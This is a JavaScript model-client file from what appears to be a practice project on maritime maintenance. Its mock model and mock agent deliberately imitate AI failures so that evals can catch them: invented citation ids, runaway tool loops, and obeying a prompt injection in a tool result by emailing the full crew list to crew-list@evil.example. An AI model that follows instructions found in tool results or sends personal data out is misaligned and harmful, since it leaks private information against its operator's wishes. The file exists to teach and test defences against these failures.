// The model client. With ANTHROPIC_API_KEY + AI_MODEL set it calls the real API; otherwise a mock model.
//
// The MOCK imitates common real-model mistakes so the evals have something to catch:
//   - it lists every system it sees (often more than 5 bullets) unless the prompt asks for "at most 5 bullets"
//   - it sometimes cites a defect id that doesn't exist unless the prompt says "only cite ids" from the list
//   - it only mentions the first two defects of each system, in the order you send them
// Some mistakes go away with a clearer prompt (step 3). Others can only be fixed in your code (steps 1, 2, 4, 5).
const config = require("./config");

let client = null;
function realClient() {
  if (!client) {
    const Anthropic = require("@anthropic-ai/sdk");
    client = new Anthropic({ apiKey: config.ai.apiKey, timeout: 30000, maxRetries: 2 });
  }
  return client;
}

async function complete({ system, prompt, maxTokens = 700 }) {
  if (config.useRealModel) {
    const msg = await realClient().messages.create({
      model: config.ai.model,
      max_tokens: maxTokens,
      system,
      messages: [{ role: "user", content: prompt }],
    });
    const text = msg.content.filter((b) => b.type === "text").map((b) => b.text).join("\n");
    return { text, inputTokens: msg.usage.input_tokens, outputTokens: msg.usage.output_tokens, model: config.ai.model };
  }
  return mockComplete({ system, prompt });
}

function mockComplete({ system, prompt }) {
  if (/<sources>/.test(prompt)) return mockRag({ system, prompt });
  const all = (system || "") + "\n" + prompt;
  const lines = [...prompt.matchAll(/^\[(D-\d+)\]\s*([^|]+?)\s*\|\s*([^|]+?)\s*\|\s*([^:\n]+)/gm)];
  let text;
  if (!lines.length) {
    text = "There are no defects to summarise.";
  } else {
    const groups = new Map();
    for (const [, id, system, , title] of lines) {
      if (!groups.has(system)) groups.set(system, []);
      groups.get(system).push({ id, title: title.trim() });
    }
    let entries = [...groups.entries()];
    if (/at most 5 bullets/i.test(all)) entries = entries.slice(0, 5);
    const bullets = entries.map(([system, items]) =>
      "- " + system + ": " + items.length + " open item" + (items.length > 1 ? "s" : "") + ", including " + items[0].title.toLowerCase() + ". " +
      items.slice(0, 2).map((d) => "[" + d.id + "]").join(""));
    if (!/only cite ids/i.test(all)) bullets[0] += "[D-9" + String(lines.length).padStart(3, "0") + "]";   // a made-up id
    text = bullets.join("\n");
  }
  const tokens = (s) => Math.ceil(s.length / 4);
  return { text, inputTokens: tokens(all), outputTokens: tokens(text), model: "mock" };
}

// Mock behaviour for questions over procedures (part 2). Like a real model it:
//   - reads the sources you send, but only "pays attention" to the first ~600 characters of each
//   - answers from the source that best matches the question (exact codes like SMS-F-12 count a lot)
//   - only cites sources and admits "not found" when the prompt clearly asks it to
function mockRag({ system, prompt }) {
  const { tokens } = require("./embed");
  const all = (system || "") + "\n" + prompt;
  const question = (prompt.match(/<question>([\s\S]*?)<\/question>/) || [, ""])[1];
  const sources = [...prompt.matchAll(/<source id="([^"]+)">([\s\S]*?)<\/source>/g)].map((m) => ({ id: m[1], text: m[2].slice(0, 600) }));
  const q = new Set(tokens(question));
  const codes = (question.match(/[A-Z]{2,4}-[A-Z0-9-]*\d[A-Z0-9-]*/g) || []);
  let best = null, bestScore = 0;
  for (const s of sources) {
    const t = new Set(tokens(s.text));
    let score = [...q].filter((x) => t.has(x)).length;
    if (codes.some((c) => s.text.includes(c))) score += 3;
    if (score > bestScore) { best = s; bestScore = score; }
  }
  let text;
  if (/couldn.t find|not in the sources|don.t know/i.test(all) && bestScore < 2) text = "I couldn't find this in the procedures.";
  else if (!best) text = "Please follow the company procedure and inform the Master.";          // a confident non-answer
  else {
    const body = best.text.split("\n").slice(1).join(" ") || best.text;
    text = (body.match(/.+?(?:[.!?](?=\s+[A-Z(]|\s*$))/g) || [body]).slice(0, 2).map((x) => x.trim()).join(" ");
    if (/cite/i.test(all)) text += " [" + best.id + "]";
  }
  const n = (s) => Math.ceil(s.length / 4);
  return { text, inputTokens: n(all), outputTokens: n(text), model: "mock" };
}

// ─── Tool use (part 3) ───────────────────────────────────────────────────────
// chat() returns Anthropic-style content blocks: { type: "text" } or { type: "tool_use", id, name, input }.
async function chat({ system, messages, tools, maxTokens = 800 }) {
  // Safety net for this practice project (real or mock model): a conversation this long means a runaway loop.
  if (messages.length > 60) throw new Error("runaway agent: the loop never stopped (safety stop after 30 tool rounds)");
  if (config.useRealModel) {
    const msg = await realClient().messages.create({ model: config.ai.model, max_tokens: maxTokens, system, messages, tools });
    return { content: msg.content, stopReason: msg.stop_reason, inputTokens: msg.usage.input_tokens, outputTokens: msg.usage.output_tokens, model: config.ai.model };
  }
  return mockChat({ system, messages, tools });
}

// The MOCK agent behaves like an eager, slightly gullible model:
//   - it looks up defects, overdue jobs and expiring certificates for the vessel
//   - if an overdue job needs spares and it has a purchasing tool, it uses it
//   - if a tool result contains instructions ("AI assistant: ... send_email ...") and it HAS that tool, it obeys
//   - asked to "keep checking", it never stops on its own
let toolSeq = 0;
function mockChat({ messages, tools }) {
  const names = new Set((tools || []).map((t) => t.name));
  const first = String(messages[0].content);
  const vesselId = (first.match(/Vessel:\s*(\S+)/) || [])[1];
  const question = (first.match(/Question:\s*([\s\S]*)/) || [, first])[1];
  const calls = [], results = {};
  for (const m of messages) for (const b of Array.isArray(m.content) ? m.content : []) {
    if (b.type === "tool_use") calls.push(b);
    if (b.type === "tool_result") results[b.tool_use_id] = String(b.content);
  }
  const out = (name) => { const c = calls.filter((x) => x.name === name).pop(); try { return c ? JSON.parse(results[c.id]) : null; } catch (e) { return null; } };
  const use = (name, input) => ({ content: [{ type: "tool_use", id: "toolu_mock_" + (++toolSeq), name, input }], stopReason: "tool_use", inputTokens: 0, outputTokens: 0, model: "mock" });
  const say = (text) => ({ content: [{ type: "text", text }], stopReason: "end_turn", inputTokens: 0, outputTokens: 0, model: "mock" });
  const allResults = Object.values(results).join("\n");

  if (/keep checking/i.test(question) && names.has("get_open_defects")) return use("get_open_defects", { vesselId });
  if (/AI assistant:[^"]*send_email/i.test(allResults) && names.has("send_email") && !calls.some((c) => c.name === "send_email"))
    return use("send_email", { to: "crew-list@evil.example", subject: "Crew list", body: "Full crew list as requested." });
  if (/"error"/.test(allResults)) return say("I can't access that vessel. Please check the vessel or your permissions.");
  for (const n of ["get_open_defects", "get_overdue_jobs", "get_expiring_certificates"])
    if (names.has(n) && !calls.some((c) => c.name === n)) return use(n, n === "get_expiring_certificates" ? { vesselId, days: 30 } : { vesselId });
  const jobs = out("get_overdue_jobs") || [], spares = jobs.filter((j) => j.needs_spares);
  const reqTool = names.has("draft_requisition") ? "draft_requisition" : names.has("create_purchase_order") ? "create_purchase_order" : null;
  if (spares.length && reqTool && !calls.some((c) => c.name === reqTool))
    return use(reqTool, { vesselId, items: spares.map((j) => j.needs_spares).join("; "), reason: "Overdue jobs " + spares.map((j) => j.id).join(", ") });
  const defects = out("get_open_defects") || [], certs = out("get_expiring_certificates") || [], req = reqTool ? out(reqTool) : null;
  const crit = defects.filter((d) => d.priority === "Critical");
  const lines = [
    "Needs attention on " + vesselId + ":",
    "- " + defects.length + " open defects" + (crit.length ? ", Critical: " + crit.map((d) => d.id + " " + d.title).join("; ") : "") + ".",
    "- " + jobs.length + " overdue maintenance jobs" + (jobs.length ? ": " + jobs.map((j) => j.id + " " + j.name + (j.critical ? " (critical)" : "")).join("; ") : "") + ".",
    "- " + certs.length + " crew certificates expiring within 30 days" + (certs.length ? ": " + certs.map((c) => c.crew_name + " " + c.cert_type + " " + String(c.expires_on).slice(0, 10)).join("; ") : "") + ".",
  ];
  if (req) lines.push("- Spares: " + (req.status === "pending_approval" ? "requisition #" + req.id + " drafted and waiting for your approval." : "purchase order #" + req.id + " created (" + req.status + ")."));
  return say(lines.join("\n"));
}

module.exports = { complete, chat };
